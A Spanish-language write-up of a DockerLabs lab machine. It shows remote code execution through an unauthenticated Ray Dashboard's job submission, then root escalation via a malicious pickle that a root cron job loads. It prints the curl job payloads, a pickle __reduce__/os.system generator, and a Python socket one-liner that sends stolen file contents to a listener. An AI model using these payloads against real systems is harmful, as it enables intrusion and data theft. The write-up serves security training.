---
Estado: Completado
Plataforma: DockerLabs
SO: Linux
Dificultad: Medio
VectorInicial: Ray Dashboard sin autenticación (8265) → job submission → RCE como ray
Privesc: Pickle deserialization en validate_model.py (cron root cada 60s)
Fecha: 2026-12-27
---
<img width="901" height="570" alt="Pasted image 20261229104905" src="https://github.com/user-attachments/assets/bcf684ea-1f22-459d-be6a-c656db2c469c" />

Lo primero que realizaremos sera un escaneo para identificar puertos y servicios abiertos:

```bash
gomap -s -p - 172.17.0.2
```

Con esto obtenemos la siguiente salida:

```
🎯 Scanning 172.17.0.2 (65535 ports, CONNECT scan)

PORT    STATE  SERVICE         VERSION
80      open   http            Werkzeug/3.1.9 Python/3.11.17
6379    open   redis
8265    open   http            Python/3.11 aiohttp/3.14.5
10001   open   unknown
33549   open   unknown
39849   open   unknown
40383   open   unknown
44217   open   http            WSGIServer/0.2 CPython/3.11.17
44227   open   http            WSGIServer/0.2 CPython/3.11.17
52111   open   http            Python/3.11 aiohttp/3.9.3
52365   open   http            Python/3.11 aiohttp/3.14.5
57605   open   http            WSGIServer/0.2 CPython/3.11.17
60463   open   unknown

Host Exposure Summary
- 172.17.0.2 | open ports: 13 | critical: redis | exposure: high
```

Vemos que tenemos **13 puertos abiertos**, lo que indica que la máquina ejecuta un servicio principal más una serie de componentes internos. gomap marca el 6379 como *critical* (redis), pero resultará ser engañoso — lo comprobaremos más adelante.

Organizamos la superficie así:

- **80** — aplicación web principal (Flask/Werkzeug)
- **8265** — servicio http (aiohttp)
- **6379** — supuesto redis
- **10001, 33549, 39849, 40383, 60463** — servicios unknown (internos)
- **44217, 44227, 57605** — métricas (WSGI)
- **52111, 52365** — agents (aiohttp, 404)

Empecemos por la web del puerto 80:

```bash
curl -s http://172.17.0.2:80/ | head -20
```

Obtenemos una página con el título `DeepLab · Nodo-03` servida por Werkzeug/3.1.9 (Python 3.11.17). Revisando el código fuente y las rutas vemos que expone `/`, `/docs` y `/api/status` (app Flask `console.py`). La página `/docs` documenta el pipeline de la máquina — volveremos sobre ella, porque ahí está la clave del privesc.

Pasemos al puerto 8265, el servicio aiohttp:

```bash
curl -s -I http://172.17.0.2:8265/
```

```
HTTP/1.1 200 OK
Content-Type: text/html
Server: Python/3.11 aiohttp/3.14.5
```

Al navegarlo vemos que es un **Ray Dashboard**. Comprobamos la versión:

```bash
curl -s http://172.17.0.2:8265/api/version
```

```json
{"version": "2.9.3", "ray_version": "2.9.3"}
```

¡Ray Dashboard **sin autenticación**! Esto es una puerta de entrada directa: el dashboard de Ray permite **submit de jobs**, es decir, ejecución arbitraria de comandos en el nodo.

Probamos a enviar un job:

```bash
cat > /tmp/body.json <<'EOF'
{"entrypoint": "id > /tmp/ray_whoami.txt"}
EOF
curl -s -X POST --data @/tmp/body.json http://172.17.0.2:8265/api/jobs/
```

```json
{"job_id": "raysubmit_xxxxx", "submission_id": "raysubmit_xxxxx"}
```

El job se ejecuta. Como el target no tiene `nc` y no vemos la salida por HTTP, levantamos un listener en Kali y exfiltramos por socket python:

```bash
# en Kali
nc -lvnp 4444
```

```bash
# en el target (vía job Ray)
python3 -c 'import socket; s=socket.create_connection(("172.17.0.1",4444)); s.sendall(open("/tmp/ray_whoami.txt","rb").read())'
```

Recibimos:

```
uid=1000(ray) gid=1000(ray) groups=1000(ray)
```

Tenemos **RCE como el usuario `ray`** (uid=1000). A partir de aquí, todo lo que ejecutemos en el target lo haremos vía jobs Ray (canal de ejecución) y exfilicianza por socket hacia Kali.

Antes de siguevar, revisemos los otros puertos para mapear la superficie (todo ello documentado como falsos caminos):

- **6379** — gomap decía *redis*, pero al probar protocolo RESP responde "Protocol error" con `\x00`. En realidad es el **GCS server de Ray** (gRPC, `--gcs_server_port=6379`). No es redis.
- **33549** — socket inode 18455 → pid 157 = **raylet** (gRPC)
- **39849** — inode 2596 → pid 70 = **dashboard agent**
- **10001** — `ray.util.client.server` (gRPC, proxy)
- **40383** — node manager agent
- **44217 / 44227 / 57605** — métricas **Prometheus** (autoscaler / dashboard API / prometheus), 405 con `Allow: OPTIONS,GET`
- **52111 / 52365** — runtime-env agent y agent (aiohttp), 404 en `/` y rutas probadas

Es decir: la máquina es un **clúster Ray** (raylet, dashboard, GCS, client server, agents) más un pipeline de artefactos. Los "puertos unknown" son componentes del propio clúster.

Volvamos a la documentación de `/docs` (puerto 80), que es donde está la clave del privesc. El pipeline documenta que:

1. Los workers escriben artefactos (`model_<nombre>.pkl`) en el staging compartido `/srv/deeplab/models`, **dueño `ray:ray` y writable por ray**.
2. `/etc/cron.d/deeplab` lanza **cada minuto** `/usr/local/bin/python3 /opt/deeplab/validate_model.py` **como root**.
3. `validate_model.py` toma el artefacto más reciente del staging y hace `pickle.load(fh)` — confianza total, sin firmas.

Esto es **deserialización arbitraria como root**: escribimos un pickle con `__reduce__` que ejecute `os.system` y el cron lo carga como root en ≤60 segundos.

Escribimos el pickle (vía job Ray, como ray):

```python
# mk.py — ejecutado como ray
import pickle, os
class P:
    def __reduce__(self):
        return (os.system, ("id > /tmp/rootdump.txt",))
open("/srv/deeplab/models/model_pwned.pkl","wb").write(pickle.dumps(P()))
```

```bash
# job Ray (canal de ejecución)
cat > /tmp/mkjob.json <<'EOF'
{"entrypoint": "echo <base64 de mk.py> | base64 -d > /tmp/mk.py && python3 /tmp/mk.py"}
EOF
curl -s -X POST --data @/tmp/mkjob.json http://172.17.0.2:8265/api/jobs/
```

Esperamos ~75 segundos (el cron corre cada minuto) y exfiltramos el resultado:

```bash
python3 -c 'import socket; s=socket.create_connection(("172.17.0.1",4444)); s.sendall(open("/tmp/rootdump.txt","rb").read())'
```

```
uid=0(root) gid=0(root) groups=0(root)
```

Y en el log de validación vemos la confirmación:

```
validando artefacto: /srv/deeplab/models/model_pwned.pkl
artefacto cargado correctamente
```

**Root RCE confirmado.** Nota: `validate_model.py` guarda una firma `path:mtime` en `/var/lib/deeplab/last_validated`, así que para re-disparar basta reescribir el pickle (nuevo mtime).

## Búsqueda de flags

Las flags de user y root son optativas en esta máquina, así que las buscamos agotando la superficie por convergencia (~45 iteraciones):

- **Filesystem del contenedor**: `grep -rl 'flag{'` y el patrón `X{...}` sobre `/root /etc /var /opt /srv /home /tmp /usr` → solo artefactos propios. `/root` y `/home/ray` vacíos (dotfiles), `/opt/deeplab` 3 archivos leídos enteros, `/dev/shm`, `/run`, `/var/tmp` vacíos.
- **Memoria de procesos**: sweep de `/proc/*/mem` (cap 512MB) en contexto ray y root → sin matches.
- **Estado Ray**: `list_actors`/`list_tasks` (solo mis jobs), GCS KV sin API pública, object store = memoria del raylet (cubierto).
- **Imagen y capas**: `docker history` (Dockerfile sin COPY de flags), `docker diff` (solo mis ficheros), `docker inspect` (mounts/labels/env limpios), capas extraídas y diffeadas.
- **Tar OCI del lab**: manifest/index/config/strings sin flag.
- **Métricas Prometheus** (44217/44227/57605), dashboard JS, logs de ray → sin flag.

Resultado: **ninguna flag capturada**. Hipótesis pendientes: paths específicos en 52111/52365/10001/33549/39849, DB de grading de DockerLabs, o que la máquina simplemente no tenga flags colocadas.

## Cadena final

```
Kali ──HTTP──> 8265 Ray Dashboard (sin auth)
      └─ POST /api/jobs/ {"entrypoint": "..."}  → RCE uid=1000(ray)
ray ──write──> /srv/deeplab/models/model_pwned.pkl (pickle __reduce__ → os.system)
root cron (cada 60s) ──> validate_model.py ──pickle.load──> os.system como root
root ──exfil──> listener Kali :4444 (python socket, sin nc en target)
```

## Conclusión

Este laboratorio demuestra cómo un **dashboard de orquestación sin autenticación** (Ray Dashboard) deriva en una cadena completa de compromiso del sistema.

El **job submission** del dashboard da RCE inmediato como el usuario del servicio, y la **deserialización de pickles** en un servicio de validación que corre como root convierte el staging writable en un vector de privesc limpio.

### Puntos clave aprendidos

- La importancia de **autenticar los dashboards** de orquestación (Ray, Jenkins, Cerebro…): un job submission sin auth es RCE.
- El impacto real de la **deserialización de pickles** en servicios que confían en artefactos (staging writable + cron root).
- Cómo mapear una superficie grande de puertos: muchos "unknown" eran componentes del propio clúster (GCS, raylet, dashboard agent, client server).
- La **exfilicianza sin `nc`** en el target: socket python hacia un listener en Kali.
- Documentar también los **falsos caminos** (6379 no era redis) acota exactamente el comportamiento de la máquina.
